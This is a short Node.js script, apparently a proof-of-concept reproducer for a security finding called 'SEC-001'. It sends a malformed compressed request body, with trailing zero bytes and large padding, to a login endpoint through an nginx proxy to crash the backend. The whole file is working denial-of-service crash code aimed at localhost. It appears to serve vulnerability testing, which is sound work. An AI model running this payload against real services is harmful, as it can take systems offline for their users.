// usage: node crash-through-proxy.mjs <port> [encoding]
// Same SEC-001 shape as crash-lib's "trailing-zeros", but with generous delays and
// linger so an nginx hop (which buffers the whole request body before proxying) has
// time to actually forward it upstream before the socket closes.
import net from 'node:net';
import zlib from 'node:zlib';
const port = Number(process.argv[2]);
const enc = process.argv[3] ?? 'gzip';
const compress = { gzip: zlib.gzipSync, deflate: zlib.deflateSync, br: zlib.brotliCompressSync }[enc];
const frame = compress(Buffer.from('{"email":"a@b.invalid","password":"x"}'));
const parts = [Buffer.concat([frame, Buffer.alloc(4)]), Buffer.alloc(32 * 1024), Buffer.alloc(128 * 1024, 0x42)];
const length = parts.reduce((n, p) => n + p.length, 0);
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const sock = net.connect(port, '127.0.0.1');
let out = '';
sock.on('data', (d) => (out += d.toString('latin1')));
sock.on('error', (e) => console.log('socket error', e.message));
sock.on('close', () => console.log('connection closed; response head:', out.split('\r\n\r\n')[0] || '(none)'));
await new Promise((resolve) => sock.on('connect', resolve));
sock.write(`POST /api/v1/auth/login HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Encoding: ${enc}\r\nContent-Length: ${length}\r\n\r\n`);
for (const p of parts) { sock.write(p); await sleep(150); }
await sleep(3000);
sock.destroy();
